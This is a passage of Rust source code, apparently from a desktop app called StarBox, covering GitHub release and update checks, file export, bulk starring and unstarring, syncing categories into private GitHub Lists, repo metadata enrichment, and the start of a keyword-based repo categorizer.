        .map_err(|_| (400, "Send JSON like {\"repos\": [\"owner/repo\", ...]}".to_string()))?;
    let raw_count = parsed.get("repos").and_then(|v| v.as_array())
        .map(|a| a.len()).unwrap_or(0);
    let all_names: Vec<String> = parsed
        .get("repos")
        .and_then(|v| v.as_array())
        .map(|a| a.iter()
            .filter_map(|v| v.as_str().and_then(parse_repo_ref))
            .collect())
        .unwrap_or_default();
    let invalid = raw_count.saturating_sub(all_names.len());
    let truncated = all_names.len().saturating_sub(80);
    let names: Vec<String> = all_names.into_iter().take(80).collect();
    let mut out: Vec<Value> = Vec::new();
    let mut stopped: Option<(u16, String)> = None;
    let error_entry = |name: &str, code: u16, msg: &str| json!({
        "repo": name, "tag": "", "published_at": "", "error": msg, "code": code
    });
    for chunk in names.chunks(8) {
        if let Some((code, msg)) = &stopped {
            for name in chunk { out.push(error_entry(name, *code, msg)); }
            continue;
        }
        if Instant::now() >= deadline {
            stopped = Some((504, DEADLINE_MSG.to_string()));
            for name in chunk { out.push(error_entry(name, 504, DEADLINE_MSG)); }
            continue;
        }
        let results: Vec<(String, Result<Value, (u16, String)>)> = std::thread::scope(|scope| {
            let handles: Vec<_> = chunk.iter().map(|name| {
                scope.spawn(move || {
                    let url = format!("https://api.github.com/repos/{name}/releases/latest");
                    github_get(&url, token, false, Some(deadline))
                })
            }).collect();
            handles.into_iter().zip(chunk.iter().cloned())
                .map(|(h, name)| (name, h.join().unwrap_or_else(|_| Err((500, "fetch crashed".to_string())))))
                .collect()
        });
        for (name, result) in results {
            match result {
                Ok(v) => out.push(json!({
                    "repo": name,
                    "tag": v.get("tag_name").and_then(|t| t.as_str()).unwrap_or(""),
                    "name": v.get("name").and_then(|t| t.as_str()).unwrap_or(""),
                    "published_at": v.get("published_at").and_then(|t| t.as_str()).unwrap_or(""),
                    "url": v.get("html_url").and_then(|t| t.as_str()).unwrap_or(""),
                })),
                // 404 = no releases yet (normal, silent). Anything else is
                // surfaced so the UI can toast once instead of the inbox
                // silently going stale.
                Err((404, _)) => out.push(json!({"repo": name, "tag": "", "published_at": ""})),
                Err((code, msg)) => {
                    out.push(error_entry(&name, code, &msg));
                    // Stop before the next batch on auth/rate-limit answers.
                    if fatal_github_status(code, &msg) && stopped.is_none() {
                        stopped = Some((code, msg));
                    }
                }
            }
        }
    }
    Ok(releases_reply(out, invalid, truncated, token.is_some(), stopped))
}

/// Split "v2.22.0", "2.22.0-rc.1" or "2.22" into numbers plus a pre-release
/// flag. Returns None when the tag is not a numeric version.
fn version_parts(raw: &str) -> Option<(Vec<u64>, bool)> {
    let s = raw.trim();
    let s = s.strip_prefix('v').or_else(|| s.strip_prefix('V')).unwrap_or(s);
    let (core, pre) = match s.split_once('-') {
        Some((core, rest)) => (core, !rest.trim().is_empty()),
        None => (s, false),
    };
    let core = core.split('+').next().unwrap_or(core);
    if core.is_empty() {
        return None;
    }
    let nums: Option<Vec<u64>> = core.split('.').map(|p| p.parse::<u64>().ok()).collect();
    nums.map(|n| (n, pre))
}

/// True when `latest` is a newer release than `current`. Missing trailing
/// numbers count as zero, a pre-release sorts before its final release, and
/// tags that are not numeric versions never count as an update.
fn is_newer_version(latest: &str, current: &str) -> bool {
    let (Some((mut a, pre_a)), Some((mut b, pre_b))) =
        (version_parts(latest), version_parts(current))
    else { return false; };
    let len = a.len().max(b.len());
    a.resize(len, 0);
    b.resize(len, 0);
    match a.cmp(&b) {
        std::cmp::Ordering::Greater => true,
        std::cmp::Ordering::Less => false,
        std::cmp::Ordering::Equal => pre_b && !pre_a,
    }
}

/// Shape of the GET /api/update reply: this build's version plus the latest
/// GitHub release of StarBox. `error` stays empty on success. `url` is the
/// release page when GitHub sent one on github.com, else the releases list.
fn update_release_reply(current: &str, releases_url: &str, rel: &Value) -> Value {
    let gh = |key: &str| rel.get(key).and_then(|v| v.as_str()).unwrap_or("");
    let tag = gh("tag_name");
    let latest = tag.strip_prefix('v').or_else(|| tag.strip_prefix('V')).unwrap_or(tag);
    let notes: String = gh("body").trim().chars().take(UPDATE_NOTES_MAX).collect();
    let mut url = releases_url.to_string();
    if gh("html_url").starts_with("https://github.com/") {
        url = gh("html_url").to_string();
    }
    let mut out = json!({
        "current": current,
        "latest": latest,
        "url": url,
        "published_at": gh("published_at"),
        "notes": notes,
        "update_available": !latest.is_empty() && is_newer_version(latest, current),
        "error": "",
    });
    if latest.is_empty() {
        out["error"] = json!("The latest release has no tag name.");
    }
    out
}

/// GET /api/update — compare this build with the latest GitHub release of
/// StarBox. Always answers with `current` so the Updates dialog can show the
/// running version even when GitHub cannot be reached.
fn update_check(token: Option<&str>, deadline: Instant) -> Value {
    let current = env!("CARGO_PKG_VERSION");
    let releases_url = format!("https://github.com/{UPDATE_REPO}/releases");
    let api = format!("https://api.github.com/repos/{UPDATE_REPO}/releases/latest");
    // force=true revalidates the cached release with If-None-Match, so every
    // launch asks GitHub and a 304 costs no rate limit.
    match github_get_full(&api, token, false, true, Some(deadline)) {
        Ok((rel, _)) => update_release_reply(current, &releases_url, &rel),
        Err((404, _)) => json!({
            "current": current,
            "latest": "",
            "url": releases_url,
            "update_available": false,
            "error": format!("No published release found for {UPDATE_REPO}."),
        }),
        Err((_, msg)) => json!({
            "current": current,
            "latest": "",
            "url": releases_url,
            "update_available": false,
            "error": msg,
        }),
    }
}

/// POST /api/export {"filename": "starbox-catalog.json", "content": "..."}
/// Writes into ~/Downloads and returns the path. Blob-URL downloads no-op
/// in WKWebView, so the desktop app exports through here; the browser UI
/// falls back to a normal download if this fails.
fn export_file(body: &str) -> Result<Value, (u16, String)> {
    let parsed: Value = serde_json::from_str(body)
        .map_err(|_| (400, "Send JSON like {\"filename\": \"x.md\", \"content\": \"...\"}".to_string()))?;
    let filename = parsed.get("filename").and_then(|v| v.as_str()).unwrap_or("");
    let content = parsed.get("content").and_then(|v| v.as_str())
        .ok_or((400, "Export needs string content.".to_string()))?;
    // Basename only, safe charset, known extensions.
    let safe = !filename.is_empty() && filename.len() <= 80
        && filename.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        && !filename.starts_with('.')
        && [".json", ".md", ".txt"].iter().any(|e| filename.ends_with(e));
    if !safe {
        return Err((400, "Invalid export filename.".into()));
    }
    let home = std::env::var("HOME").or_else(|_| std::env::var("USERPROFILE"))
        .map_err(|_| (500, "No home directory.".to_string()))?;
    let dir = std::path::Path::new(&home).join("Downloads");
    std::fs::create_dir_all(&dir)
        .map_err(|e| (500, format!("Could not create Downloads: {e}")))?;
    // Don't clobber: name (2).ext, name (3).ext, ...
    let (stem, ext) = filename.rsplit_once('.').unwrap();
    // create_new: never follow a symlink or clobber an existing file.
    let mut n = 1;
    loop {
        let path = if n == 1 { dir.join(filename) }
            else { dir.join(format!("{stem} ({n}).{ext}")) };
        let mut opts = std::fs::OpenOptions::new();
        opts.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            opts.mode(0o600);
        }
        match opts.open(&path) {
            Ok(mut f) => {
                use std::io::Write;
                if let Err(e) = f.write_all(content.as_bytes()) {
                    drop(f);
                    let _ = std::fs::remove_file(&path);
                    return Err((500, format!("Could not write export: {e}")));
                }
                return Ok(json!({"ok": true, "path": path.display().to_string()}));
            }
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => { n += 1; continue; }
            Err(e) => return Err((500, format!("Could not write export: {e}"))),
        }
    }
}

/// Returns (data, per-alias errors). Partial data + errors is normal
/// GraphQL; callers count per-alias instead of assuming whole-batch success.
/// The error bool marks fatal auth/rate-limit answers that should stop loops.
fn graphql(token: &str, query: &str, variables: Value, deadline: Instant)
    -> Result<(Value, Vec<(String, String)>), (bool, String)> {
    let timeout = remaining_timeout(deadline).map_err(|(_, msg)| (true, msg))?;
    let agent = agent();
    let mut resp = agent
        .post("https://api.github.com/graphql")
        .config()
        .timeout_global(Some(timeout))
        .build()
        .header("User-Agent", concat!("StarBox/", env!("CARGO_PKG_VERSION")))
        .header("Authorization", &format!("Bearer {}", token.trim()))
        .send_json(json!({"query": query, "variables": variables}))
        .map_err(|e| {
            if Instant::now() >= deadline {
                (true, DEADLINE_MSG.to_string())
            } else {
                (false, format!("Could not reach api.github.com: {e}"))
            }
        })?;
    let code = resp.status().as_u16();
    if code != 200 {
        let msg = github_error_message(&mut resp, code);
        return Err((matches!(code, 401 | 403 | 429), msg));
    }
    let body: Value = read_json_capped(&mut resp, MAX_JSON_BYTES)
        .map_err(|_| (false, "GitHub sent something unreadable.".to_string()))?;
    let errors: Vec<(String, String)> = body.get("errors").and_then(|e| e.as_array())
        .map(|arr| arr.iter().map(|e| {
            let alias = e.pointer("/path/0").and_then(|p| p.as_str()).unwrap_or("").to_string();
            let msg = e.get("message").and_then(|m| m.as_str()).unwrap_or("GraphQL error").to_string();
            (alias, msg)
        }).collect())
        .unwrap_or_default();
    if let Some(data) = body.get("data").filter(|d| !d.is_null()) {
        return Ok((data.clone(), errors));
    }
    if let Some((_, msg)) = errors.first() {
        return Err((fatal_github_message(msg), msg.clone()));
    }
    Ok((json!({}), errors))
}

/// Parse {"repos": ["owner/repo", ...]} for star writes: valid repo names,
/// capped at 200 per request, plus how many were dropped by the cap.
fn star_write_names(body: &str) -> Result<(Vec<String>, usize), (u16, String)> {
    let parsed: Value = serde_json::from_str(body)
        .map_err(|_| (400, "Send JSON like {\"repos\": [\"owner/repo\"]}".to_string()))?;
    let all_names: Vec<String> = parsed.get("repos").and_then(|v| v.as_array())
        .map(|a| a.iter().filter_map(|v| v.as_str().and_then(parse_repo_ref)).collect())
        .unwrap_or_default();
    let truncated = all_names.len().saturating_sub(200);
    let names: Vec<String> = all_names.into_iter().take(200).collect();
    if names.is_empty() {
        return Err((400, "No valid repos given.".into()));
    }
    Ok((names, truncated))
}

/// POST /api/unstar {"repos": ["owner/repo", ...]} — needs a classic token
/// with `public_repo` (star-write) scope.
fn unstar(body: &str, token: Option<&str>, deadline: Instant) -> Result<Value, (u16, String)> {
    write_stars(body, token, false, deadline)
}

/// POST /api/restar {"repos": ["owner/repo", ...]} — Undo for Unstar:
/// stars the repos on GitHub again. Needs the same token scope as unstar.
fn restar(body: &str, token: Option<&str>, deadline: Instant) -> Result<Value, (u16, String)> {
    write_stars(body, token, true, deadline)
}

/// Send one star write for `url`: PUT to star, DELETE to unstar.
fn send_star_write(agent: &ureq::Agent, url: &str, token: &str, star: bool, timeout: Duration)
    -> Result<ureq::http::Response<ureq::Body>, ureq::Error> {
    let ua = concat!("StarBox/", env!("CARGO_PKG_VERSION"));
    let auth = format!("Bearer {}", token.trim());
    if star {
        agent.put(url)
            .config()
            .timeout_global(Some(timeout))
            .build()
            .header("User-Agent", ua)
            .header("Authorization", &auth)
            .header("Accept", "application/vnd.github+json")
            .send_empty()
    } else {
        agent.delete(url)
            .config()
            .timeout_global(Some(timeout))
            .build()
            .header("User-Agent", ua)
            .header("Authorization", &auth)
            .header("Accept", "application/vnd.github+json")
            .call()
    }
}

enum StarWriteResult { Done, Failed { fatal: bool, msg: String } }

/// Star (`star = true`, PUT) or unstar (`star = false`, DELETE) each repo for
/// the signed-in user. GitHub answers 204 on success. Chunks of 8 run in
/// parallel, so a bulk Undo stays quick without tripping GitHub's burst limits.
fn write_stars(body: &str, token: Option<&str>, star: bool, deadline: Instant) -> Result<Value, (u16, String)> {
    let token = token.ok_or((401, if star {
        "Undoing an Unstar needs a classic GitHub token with the public_repo box ticked. Add one under GitHub Token in the sidebar.".to_string()
    } else {
        "Unstarring needs a classic GitHub token with the public_repo box ticked. Add one under GitHub Token in the sidebar.".to_string()
    }))?;
    let (names, truncated) = star_write_names(body)?;
    let mut confirmed = Vec::new();
    let mut errors: Vec<Value> = Vec::new();
    let mut stopped: Option<String> = None;
    for chunk in names.chunks(8) {
        if let Some(msg) = &stopped {
            for name in chunk { errors.push(json!({"input": name, "error": msg})); }
            continue;
        }
        if Instant::now() >= deadline {
            stopped = Some(DEADLINE_MSG.to_string());
            for name in chunk { errors.push(json!({"input": name, "error": DEADLINE_MSG})); }
            continue;
        }
        let results: Vec<StarWriteResult> = std::thread::scope(|scope| {
            let handles: Vec<_> = chunk.iter().map(|name| {
                scope.spawn(move || {
                    let timeout = match remaining_timeout(deadline) {
                        Ok(t) => t,
                        Err((_, msg)) => return StarWriteResult::Failed { fatal: false, msg },
                    };
                    let agent = agent();
                    let url = format!("https://api.github.com/user/starred/{name}");
                    match send_star_write(&agent, &url, token, star, timeout) {
                        Ok(resp) if resp.status().as_u16() == 204 => StarWriteResult::Done,
                        Ok(resp) => {
                            let code = resp.status().as_u16();
                            StarWriteResult::Failed {
                                fatal: matches!(code, 401 | 403 | 429),
                                msg: format!("GitHub API error {code}. Token may lack star-write scope."),
                            }
                        }
                        Err(e) => StarWriteResult::Failed { fatal: false, msg: e.to_string() },
                    }
                })
            }).collect();
            handles.into_iter().map(|h| h.join().unwrap_or_else(|_|
                StarWriteResult::Failed { fatal: false, msg: "crashed".to_string() })).collect()
        });
        for (name, result) in chunk.iter().zip(results) {
            match result {
                StarWriteResult::Done => confirmed.push(name),
                StarWriteResult::Failed { fatal, msg } => {
                    if fatal && stopped.is_none() { stopped = Some(msg.clone()); }
                    errors.push(json!({"input": name, "error": msg}));
                }
            }
        }
    }
    let count_key = if star { "starred" } else { "unstarred" };
    Ok(json!({(count_key): confirmed.len(), "confirmed": confirmed, "errors": errors, "truncated": truncated}))
}

// Validate every destination before the first mutation, including categories
// from later batches. Never assume a list with the right name is private.
fn private_list_ids(data: &Value, wanted: &HashSet<String>)
    -> Result<HashMap<String, String>, (u16, String)>
{
    let incomplete = || (502, "GitHub returned incomplete list details. Sync stopped.".to_string());
    if data.pointer("/viewer/lists/pageInfo/hasNextPage") != Some(&Value::Bool(false)) {
        return Err(incomplete());
    }
    let nodes = data.pointer("/viewer/lists/nodes").and_then(Value::as_array).ok_or_else(incomplete)?;
    let mut ids = HashMap::new();
    for node in nodes {
        let name = node["name"].as_str().ok_or_else(incomplete)?;
        let key = name.to_lowercase();
        if !wanted.contains(&key) { continue; }
        if node["isPrivate"].as_bool() != Some(true) {
            return Err((409, format!("GitHub list “{name}” could not be verified as private. Make it private or rename it before syncing.")));
        }
        ids.insert(key, node["id"].as_str().ok_or_else(incomplete)?.to_string());
    }
    Ok(ids)
}

/// POST /api/lists-sync {"items": [{"repo": "owner/repo", "category": "AI & ML"}]}
/// Mirrors StarBox categories into native GitHub Lists. NOTE:
/// updateUserListsForItem replaces an item's entire list membership, so a
/// synced repo ends up in exactly its StarBox category list. Needs a token
/// with `user` scope. Lists cap at 32 per user on GitHub's side.
fn lists_sync(body: &str, token: Option<&str>, deadline: Instant) -> Result<Value, (u16, String)> {
    let token = token.ok_or((401,
        "GitHub Lists sync needs a classic GitHub token with the user box ticked. Add one under GitHub Token in the sidebar.".to_string()))?;
    let parsed: Value = serde_json::from_str(body)
        .map_err(|_| (400, "Send JSON like {\"items\": [{\"repo\": \"owner/repo\", \"category\": \"AI & ML\"}]}".to_string()))?;
    let raw_items: Vec<(String, String)> = parsed.get("items").and_then(|v| v.as_array())
        .map(|a| a.iter().filter_map(|it| {
            let repo = it.get("repo").and_then(|v| v.as_str()).and_then(parse_repo_ref)?;
            let cat = it.get("category").and_then(|v| v.as_str())?.trim().to_string();
            if cat.is_empty() || cat.len() > 60 { return None; }
            Some((repo, cat))
        }).collect())
        .unwrap_or_default();
    if parsed["items"].as_array().is_some_and(|rows| rows.len() != raw_items.len()) {
        return Err((400, "Check project names and categories before syncing.".into()));
    }
    let truncated = raw_items.len().saturating_sub(1000);
    let mut seen_items = HashSet::new();
    let items: Vec<(String, String)> = raw_items.into_iter()
        .filter(|(repo, _)| seen_items.insert(repo.to_lowercase()))
        .take(1000).collect();
    if items.is_empty() {
        return Err((400, "Nothing to sync.".into()));
    }

    let mut wanted: HashSet<String> = items.iter().map(|(_, c)| c.to_lowercase()).collect();
    if let Some(categories) = parsed["categories"].as_array() {
        wanted.extend(categories.iter().filter_map(Value::as_str).map(|c| c.trim().to_lowercase()));
    }
    let (data, list_errors) = graphql(token,
        "query { viewer { lists(first: 100) { pageInfo { hasNextPage } nodes { id name isPrivate } } } }", json!({}), deadline)
        .map_err(|(_, e)| (502, e))?;
    if let Some((_, msg)) = list_errors.first() {
        return Err((502, format!("Reading your GitHub Lists failed: {msg}")));
    }
    let mut list_ids = private_list_ids(&data, &wanted)?;
    // Create missing category lists.
    let mut created: Vec<String> = Vec::new();
    let cats: Vec<String> = {
        let mut seen = HashSet::new();
        items.iter().map(|(_, c)| c.clone()).filter(|c| seen.insert(c.clone())).collect()
    };
    for cat in &cats {
        if list_ids.contains_key(&cat.to_lowercase()) { continue; }
        if Instant::now() >= deadline {
            return Err((504, format!("Stopped after 2 minutes while creating list {cat} — run Sync Lists again to continue.")));
        }
        let (data, gql_errors) = graphql(token,
            "mutation($name: String!) { createUserList(input: {name: $name, description: \"Organized by StarBox\", isPrivate: true}) { list { id isPrivate } } }",
            json!({"name": cat}), deadline)
            .map_err(|(_, e)| (502, format!("Creating list {cat}: {e}")))?;
        if let Some((_, msg)) = gql_errors.iter().find(|(_, m)| fatal_github_message(m)) {
            return Err((403, format!("Creating list {cat}: {msg}")));
        }
        if data.pointer("/createUserList/list/isPrivate").and_then(Value::as_bool) != Some(true) {
            return Err((502, format!("Could not verify that the new list “{cat}” is private.")));
        }
        let id = data.pointer("/createUserList/list/id").and_then(|v| v.as_str())
            .ok_or((502, format!("Creating list {cat}: no id returned")))?;
        list_ids.insert(cat.to_lowercase(), id.to_string());
        created.push(cat.clone());
    }

    // Repo node IDs in batches, then aliased membership mutations.
    let mut confirmed = Vec::new();
    let mut errors: Vec<Value> = Vec::new();
    for chunk in items.chunks(20) {
        if Instant::now() >= deadline {
            errors.push(json!({"error": "Stopped after 2 minutes — run Sync Lists again to continue."}));
            break;
        }
        let mut query = String::from("query {");
        for (i, (repo, _)) in chunk.iter().enumerate() {
            let (owner, name) = repo.split_once('/').unwrap();
            query.push_str(&format!(" r{i}: repository(owner: {owner:?}, name: {name:?}) {{ id }}"));
        }
        query.push('}');
        let data = match graphql(token, &query, json!({}), deadline) {
            Ok((d, gql_errors)) => {
                if let Some((_, msg)) = gql_errors.iter().find(|(_, m)| fatal_github_message(m)) {
                    errors.push(json!({"error": msg}));
                    break;
                }
                d
            }
            Err((fatal, e)) => {
                errors.push(json!({"error": e}));
                if fatal { break; }
                continue;
            }
        };
        let mut mutation = String::from("mutation {");
        let mut count = 0usize;
        for (i, (repo, cat)) in chunk.iter().enumerate() {
            let Some(node_id) = data.pointer(&format!("/r{i}/id")).and_then(|v| v.as_str()) else {
                errors.push(json!({"input": repo, "error": "repo not found"}));
                continue;
            };
            let list_id = &list_ids[&cat.to_lowercase()];
            mutation.push_str(&format!(
                " m{i}: updateUserListsForItem(input: {{itemId: {node_id:?}, listIds: [{list_id:?}]}}) {{ clientMutationId }}"));
            count += 1;
        }
        mutation.push('}');
        if count == 0 { continue; }
        let mut fatal_error = false;
        match graphql(token, &mutation, json!({}), deadline) {
            Ok((data, gql_errors)) => {
                // Count per-alias: a partially failed chunk must not
                // overcount synced repos.
                for (i, (repo, _)) in chunk.iter().enumerate() {
                    let alias = format!("m{i}");
                    if data.get(&alias).is_some() && !data[&alias].is_null() {
                        confirmed.push(repo);
                    } else if let Some((_, msg)) = gql_errors.iter().find(|(a, _)| *a == alias) {
                        errors.push(json!({"input": repo, "error": msg}));
                    }
                }
                if let Some((_, msg)) = gql_errors.iter().find(|(_, m)| fatal_github_message(m)) {
                    errors.push(json!({"error": msg}));
                    fatal_error = true;
                }
            }
            Err((fatal, e)) => {
                errors.push(json!({"error": e}));
                fatal_error = fatal;
            }
        }
        if fatal_error { break; }
        if Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(300));
        }
    }
    Ok(json!({"synced": confirmed.len(), "confirmed": confirmed, "created_lists": created, "errors": errors, "truncated": truncated}))
}

/// POST /api/enrich {"repos": ["owner/repo", "https://github.com/owner/repo", ...]}
fn enrich(body: &str, token: Option<&str>, cache: &Cache, deadline: Instant) -> Result<Value, (u16, String)> {
    let parsed: Value = serde_json::from_str(body)
        .map_err(|_| (400, "Send JSON like {\"repos\": [\"owner/repo\", ...]}".to_string()))?;
    let raw: Vec<String> = parsed
        .get("repos")
        .and_then(|v| v.as_array())
        .map(|a| a.iter().filter_map(|v| v.as_str().map(String::from)).collect())
        .unwrap_or_default();

    if raw.len() > 2000 {
        return Err((400, format!("That's {} entries — paste at most 2,000 lines at a time.", raw.len())));
    }
    let mut names: Vec<String> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    let mut errors: Vec<Value> = Vec::new();
    for entry in &raw {
        match parse_repo_ref(entry) {
            Some(n) => {
                if seen.insert(n.to_lowercase()) {
                    names.push(n);
                }
            }
            None => {
                if !entry.trim().is_empty() && errors.len() < 50 {
                    errors.push(json!({"input": entry, "error": "Not a recognizable owner/repo or GitHub URL"}));
                }
            }
        }
    }
    if names.is_empty() {
        return Err((400, "No valid repos in that list. Use one owner/repo (or GitHub URL) per line.".into()));
    }
    if names.len() > MAX_LIST_REPOS {
        return Err((400, format!("That's {} repos — the list limit is {MAX_LIST_REPOS} at a time.", names.len())));
    }

    // With a token, GraphQL fetches ~50 repos per request. Cached repos are
    // reused first; auth/rate failures fail fast (REST would repeat them
    // per-repo); a partial GraphQL result is kept and only unreached names go
    // to REST.
    let mut repos: Vec<Repo> = Vec::new();
    let mut gql_stopped: Option<String> = None;
    let rest_names: Vec<String>;
    if let Some(t) = token {
        if names.len() > 8 {
            let mut gql_names: Vec<String> = Vec::new();
            for name in &names {
                let key = etag_key(&format!("repo:{}", name.to_lowercase()), Some(t));
                if let Some(v) = cached(cache, &key) {
                    repos.push(to_repo(&v, None));
                } else {
                    gql_names.push(name.clone());
                }
            }
            if gql_names.len() > 8 {
                match enrich_graphql(&gql_names, t, deadline, cache) {
                    GraphqlOutcome::Fatal(code, msg) => return Err((code, msg)),
                    GraphqlOutcome::Done { repos: got, not_found, fill, stopped } => {
                        for n in not_found {
                            if errors.len() < 50 {
                                errors.push(json!({"input": n, "error": "Not found on GitHub"}));
                            }
                        }
                        repos.extend(got);
                        if let Some(msg) = stopped {
                            gql_stopped = Some(msg);
                            rest_names = Vec::new();
                        } else {
                            rest_names = fill;
                        }
                    }
                    GraphqlOutcome::Unavailable => { rest_names = gql_names; }
                }
            } else {
                rest_names = gql_names;
            }
        } else {
            rest_names = names.clone();
        }
    } else {
        rest_names = names.clone();
    }

    // Fetch in parallel batches; cache each repo for an hour. Stop early on
    // rate limits/auth failures and honor the shared request deadline.
    let mut stopped: Option<String> = gql_stopped;
    for chunk in rest_names.chunks(8) {
        if Instant::now() >= deadline {
            stopped = Some("Stopped after 2 minutes — showing what finished. Run it again for the rest (finished repos are cached).".into());
            break;
        }
        let results: Vec<Result<Repo, (u16, Value)>> = std::thread::scope(|scope| {
            let handles: Vec<_> = chunk
                .iter()
                .map(|name| {
                    scope.spawn(move || {
                        let key = etag_key(&format!("repo:{}", name.to_lowercase()), token);
                        if let Some(v) = cached(cache, &key) {
                            return Ok(to_repo(&v, None));
                        }
                        let url = format!("https://api.github.com/repos/{name}");
                        match github_get(&url, token, false, Some(deadline)) {
                            Ok(v) => {
                                let repo = to_repo(&v, None);
                                store(cache, key, v);
                                Ok(repo)
                            }
                            Err((code, msg)) => Err((code, json!({"input": name, "error": msg}))),
                        }
                    })
                })
                .collect();
            handles.into_iter().map(|h| h.join().unwrap_or_else(|_| Err((500, json!({"input": "?", "error": "fetch crashed"}))))).collect()
        });
        let mut stop: Option<(u16, String)> = None;
        for r in results {
            match r {
                Ok(repo) => repos.push(repo),
                Err((code, e)) => {
                    let msg = e.get("error").and_then(|m| m.as_str()).unwrap_or("").to_string();
                    if matches!(code, 401 | 403 | 429) && stop.is_none() {
                        stop = Some((code, msg));
                    }
                    if errors.len() < 50 {
                        errors.push(e);
                    }
                }
            }
        }
        if let Some((code, msg)) = stop {
            if code == 401 && repos.is_empty() {
                return Err((401, "GitHub rejected that token. Check it, or clear it and go tokenless.".into()));
            }
            let lower = msg.to_ascii_lowercase();
            stopped = Some(if code == 401 {
                "GitHub rejected that token mid-list — showing what finished.".into()
            } else if code == 429 || lower.contains("rate limit") || lower.contains("abuse") || lower.contains("retry in") {
                "GitHub rate limit hit mid-list — showing what finished. Add a token or wait for the reset, then run it again (finished repos are cached).".into()
            } else {
                format!("GitHub refused requests mid-list (HTTP {code}) — showing what finished.")
            });
            break;
        }
    }
    if let Some(msg) = stopped {
        errors.push(json!({"input": "—", "error": msg}));
    }

    Ok(json!({
        "source": "your list",
        "partial": !errors.is_empty(),
        "count": repos.len(),
        "repos": repos,
        "errors": errors,
    }))
}

/// Accepts "owner/repo", "github.com/owner/repo", full URLs, .git suffixes,
/// and URLs with extra path (/tree/main, /releases, ...).
fn parse_repo_ref(input: &str) -> Option<String> {
    let mut s = input.trim().trim_matches(|c| c == '<' || c == '>' || c == '"' || c == '\'');
    for prefix in ["https://", "http://", "git@github.com:", "ssh://git@github.com/"] {
        if let Some(rest) = s.strip_prefix(prefix) {
            s = rest;
            break;
        }
    }
    if let Some(rest) = s.strip_prefix("www.") {
        s = rest;
    }
    if let Some(rest) = s.strip_prefix("github.com/") {
        s = rest;
    }
    let s = s.split(['?', '#']).next().unwrap_or(s);
    let parts: Vec<&str> = s.trim_matches('/').split('/').collect();
    if parts.len() < 2 {
        return None;
    }
    let owner = parts[0];
    let repo = parts[1].strip_suffix(".git").unwrap_or(parts[1]);
    // GitHub usernames can't contain dots — that also rejects stray
    // non-GitHub URLs like example.com/foo.
    let valid_owner = !owner.is_empty()
        && owner.len() <= 39
        && !owner.starts_with('-') && !owner.ends_with('-')
        && owner.chars().all(|c| c.is_ascii_alphanumeric() || c == '-');
    let valid_repo = !repo.is_empty()
        && repo.len() <= 100
        && repo.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        && repo != "." && repo != "..";
    if valid_owner && valid_repo {
        Some(format!("{owner}/{repo}"))
    } else {
        None
    }
}

fn to_repo(v: &Value, starred_at: Option<String>) -> Repo {
    let s = |k: &str| v.get(k).and_then(|x| x.as_str()).unwrap_or("").to_string();
    let n = |k: &str| v.get(k).and_then(|x| x.as_u64()).unwrap_or(0);
    let topics: Vec<String> = v
        .get("topics")
        .and_then(|t| t.as_array())
        .map(|a| a.iter().filter_map(|t| t.as_str().map(String::from)).collect())
        .unwrap_or_default();
    let owner = v
        .get("owner")
        .and_then(|o| o.get("login"))
        .and_then(|l| l.as_str())
        .unwrap_or("")
        .to_string();
    let avatar = v
        .get("owner")
        .and_then(|o| o.get("avatar_url"))
        .and_then(|l| l.as_str())
        .unwrap_or("")
        .to_string();
    let license = v
        .get("license")
        .and_then(|l| l.get("spdx_id"))
        .and_then(|l| l.as_str())
        .filter(|l| *l != "NOASSERTION")
        .unwrap_or("")
        .to_string();

    let safe_url = |u: String| {
        if u.starts_with("https://") || u.starts_with("http://") { u } else { String::new() }
    };
    let mut repo = Repo {
        id: n("id"),
        full_name: s("full_name"),
        name: s("name"),
        owner,
        avatar_url: safe_url(avatar),
        description: s("description"),
        html_url: safe_url(s("html_url")),
        homepage: safe_url(s("homepage")),
        stars: n("stargazers_count"),
        forks: n("forks_count"),
        open_issues: n("open_issues_count"),
        language: s("language"),
        topics,
        license,
        updated_at: s("updated_at"),
        pushed_at: s("pushed_at"),
        created_at: s("created_at"),
        starred_at,
        archived: v.get("archived").and_then(|x| x.as_bool()).unwrap_or(false),
        fork: v.get("fork").and_then(|x| x.as_bool()).unwrap_or(false),
        category: String::new(),
        near_category: String::new(),
    };
    let (cat, near) = categorize_scored(&repo);
    repo.category = cat.to_string();
    repo.near_category = near.map(String::from).unwrap_or_default();
    repo
}

// ---------- Auto-categorization ----------
// Scored keyword matching: topics count triple, the repo name double,
// the description once. Highest score wins; ties break by rule order.

const RULES: &[(&str, &[&str])] = &[
    ("Emulation", &[
        "emulator", "emulation", "emulate", "retroarch", "libretro", "pcsx",
        "rpcs3", "yuzu", "ryujinx", "cemu", "mame", "arcade", "gameboy", "game-boy",
        "nintendo", "playstation", "sega", "xbox", "nes", "snes", "flash player",
        "retro gaming", "rom", "gamecube", "wii", "switch emulator", "ps2", "ps3",
        "dreamcast", "dosbox", "scummvm", "dolphin-emu",
    ]),
    ("AI & ML", &[
        "ai", "llm", "llms", "machine-learning", "machine learning", "deep-learning",
        "deep learning", "neural", "gpt", "transformer", "diffusion", "chatbot",
        "artificial-intelligence", "artificial intelligence", "nlp", "computer-vision",
        "computer vision", "speech-recognition", "speech recognition", "text-to-speech",
        "whisper", "ollama", "inference", "embedding", "embeddings", "rag",
        "ai-agent", "ai agents", "agents", "agent framework", "generative-ai",
        "stable-diffusion", "pytorch", "tensorflow", "fine-tuning", "local llm",
        "run llms", "ocr", "image generation", "voice cloning", "transcription",
        "openai", "chatgpt", "claude", "huggingface", "speech-to-text",
        "text-to-image", "multimodal", "gguf", "llama", "semantic-search", "copilot",
        "large language model", "large language models", "mcp", "model-context-protocol",
        "agentic", "multi-agent", "coding-agent", "ai-coding", "code-assistant",
        "anthropic", "llmops", "evals", "prompt-engineering", "reranking",
        "guardrails", "text-generation", "text-to-video", "tts", "stt",
        "voice-assistant", "computer-use", "browser-agent", "function-calling",
        "tool-calling", "quantization", "ggml", "onnx", "mlx", "lora", "dataset",
        "ai-gateway", "claude-code", "codex", "vector-search",
    ]),
    ("Security", &[
        "security", "pentest", "penetration testing", "vulnerability", "exploit",
        "password", "password-manager", "password manager", "encryption", "vpn",
        "firewall", "osint", "hacking", "malware", "reverse-engineering",
